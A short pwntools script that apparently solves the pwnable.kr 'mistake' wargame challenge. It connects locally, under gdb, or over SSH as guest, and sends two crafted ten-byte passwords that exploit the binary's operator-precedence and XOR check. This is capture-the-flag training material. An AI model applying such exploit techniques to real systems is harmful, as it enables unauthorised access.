import argparse
from pwn import *

_p = argparse.ArgumentParser()
_p.add_argument('-d', action="store_true")
_p.add_argument('-r', action="store_true")
args = _p.parse_args()

context.terminal = ['tmux', 'splitw', '-v', '-p', '90']

PROG = './mistake'
elf = ELF(PROG)
gdb_script = ''

def start():
    if args.r:
        _ssh = ssh(PROG[2:], 'pwnable.kr', 2222, 'guest')
        return _ssh.process(PROG)
    elif args.d:
        return gdb.debug(PROG, gdb_script)
    else:
        return process(PROG)

### ------------------ EXPLOIT ------------------ ###

r = start()

pass1 = b'A' * 10
pass2 = b'@' * 10

r.send(pass1)
r.send(pass2)

r.interactive()
# Mommy, the operator priority always confuses me :(
